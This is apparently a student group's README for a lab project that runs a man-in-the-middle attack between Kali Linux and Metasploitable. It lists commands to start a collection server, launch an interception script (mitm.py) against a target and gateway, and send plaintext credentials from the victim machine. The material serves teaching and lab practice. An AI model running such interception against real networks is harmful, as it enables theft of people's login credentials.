# 695-ET-Project-C
Group 4
By: Alex Shields, Arshdeep Singh, Chad Ervin, Keshab Mondal

# How To Run
After both Kali and Metasploitable are on public network and running:

Kali Command:
Start the dummy server to send login information to
```bash
python3 -m http.server 8080 --bind 10.0.9.3
```

Start the payload
```bash
sudo python3 mitm.py \
--target 10.0.9.4 \
--gateway 10.0.9.1 \
--interface eth0 \
--cidr 10.0.9.0/24 \
--duration 300 \
--execute \
--i-have-authorization \
--enable-forwarding \
--show-payloads
```
Note: Make sure mitm.py is in the same directoy as your pwd.

Metasploitable command:
```bash
curl -i -d "username=student&password=ChadsPasswordUnencrypted!" http://10.0.9.3:8080/login
```

# Screenshots
So below is proof of it working step-by-step incase you aren't able to run it yourself.
![a](image1.png)
This shows both Kali Linux and Metasploitable running.

![a](image2.png)

# Technical Documentation
